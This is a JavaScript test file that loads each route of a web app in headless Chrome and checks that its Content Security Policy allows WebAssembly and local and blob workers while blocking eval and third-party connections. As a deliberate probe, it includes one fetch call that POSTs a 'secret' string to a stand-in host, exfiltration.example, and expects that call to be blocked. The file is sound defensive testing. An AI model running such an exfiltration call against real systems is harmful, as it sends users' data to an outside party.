// CSP in headless Chrome against a production server (ELOS_ROUTE_TEST_ORIGIN, default
// http://127.0.0.1:3100). Collects `securitypolicyviolation` events on every route and checks
// that what the app needs works (WebAssembly, local workers, blob URLs) while eval and
// connections to third-party hosts are blocked.
import assert from "node:assert/strict";
import test from "node:test";
import { openChrome } from "./support/chrome.mjs";

const ORIGIN = process.env.ELOS_ROUTE_TEST_ORIGIN ?? "http://127.0.0.1:3100";
const ROUTES = [
  "/", "/academic", "/academic/practice", "/studio", "/daily-english", "/data", "/evidence", "/learn", "/learn/technical-english",
  "/learn/visual-lab", "/notebooklm", "/progress", "/review", "/semester", "/sources", "/subjects", "/presentation",
];

const COLLECT = `window.__csp = []; document.addEventListener("securitypolicyviolation", (event) => {
  window.__csp.push({ directive: event.effectiveDirective, blocked: event.blockedURI, source: event.sourceFile });
});`;

test("no CSP violation on any route; required capabilities allowed; eval and exfiltration blocked", async () => {
  const chrome = await openChrome();
  try {
    await chrome.send("Page.addScriptToEvaluateOnNewDocument", { source: COLLECT }, chrome.sessionId);
    const header = (await fetch(ORIGIN + "/")).headers.get("content-security-policy") ?? "";
    assert.match(header, /script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval'/);
    assert.doesNotMatch(header, /'unsafe-eval'/, "pages never allow eval");
    // Bundled worker scripts (Whisper/ONNX) get their own policy; one CSP header per response.
    const html = await (await fetch(ORIGIN + "/")).text();
    const chunk = html.match(/\/_next\/static\/[^"']+\.js/)?.[0];
    assert.ok(chunk, "a static chunk is referenced");
    const chunkResponse = await fetch(ORIGIN + chunk);
    const chunkPolicy = chunkResponse.headers.get("content-security-policy") ?? "";
    assert.match(chunkPolicy, /script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval' 'unsafe-eval'/);
    assert.equal(chunkPolicy.includes(","), false, "a single policy, not two merged ones");
    assert.match(chunkPolicy, /connect-src 'self' https:\/\/huggingface\.co/);

    for (const route of ROUTES) {
      chrome.events.exceptions.length = 0;
      await chrome.send("Page.navigate", { url: ORIGIN + route }, chrome.sessionId);
      await chrome.waitFor(route);
      await new Promise((resolve) => setTimeout(resolve, 400));
      const violations = JSON.parse(await chrome.evaluate("JSON.stringify(window.__csp)"));
      assert.deepEqual(violations, [], `${route}: CSP violations`);
      assert.deepEqual(chrome.events.exceptions, [], `${route}: runtime exceptions`);
    }

    await chrome.send("Page.navigate", { url: ORIGIN + "/studio" }, chrome.sessionId);
    await chrome.waitFor("/studio");
    const probe = JSON.parse(await chrome.evaluate(`(async () => {
      const result = {};
      // Smallest valid WebAssembly module: compiling it needs 'wasm-unsafe-eval'.
      try { await WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])); result.wasm = "ok"; } catch (error) { result.wasm = String(error); }
      // Local module workers (pdf.js, Whisper) and blob workers.
      try { new Worker("/vendor/pdfjs/pdf.worker.min.mjs", { type: "module" }).terminate(); result.worker = "ok"; } catch (error) { result.worker = String(error); }
      try { const url = URL.createObjectURL(new Blob(["postMessage(1)"], { type: "text/javascript" })); new Worker(url).terminate(); result.blobWorker = "ok"; } catch (error) { result.blobWorker = String(error); }
      try { eval("1 + 1"); result.eval = "allowed"; } catch (error) { result.eval = "blocked"; }
      try { await fetch("https://exfiltration.example/collect", { method: "POST", body: "secret" }); result.exfiltration = "allowed"; } catch (error) { result.exfiltration = "blocked"; }
      await new Promise((resolve) => setTimeout(resolve, 200));
      result.violations = window.__csp.map((entry) => entry.directive);
      return JSON.stringify(result);
    })()`));
    assert.equal(probe.wasm, "ok");
    assert.equal(probe.worker, "ok");
    assert.equal(probe.blobWorker, "ok");
    assert.equal(probe.eval, "blocked");
    assert.equal(probe.exfiltration, "blocked");
    assert.deepEqual([...new Set(probe.violations)].sort(), ["connect-src", "script-src"], "only the two deliberate attempts were reported");
  } finally {
    await chrome.close();
  }
});
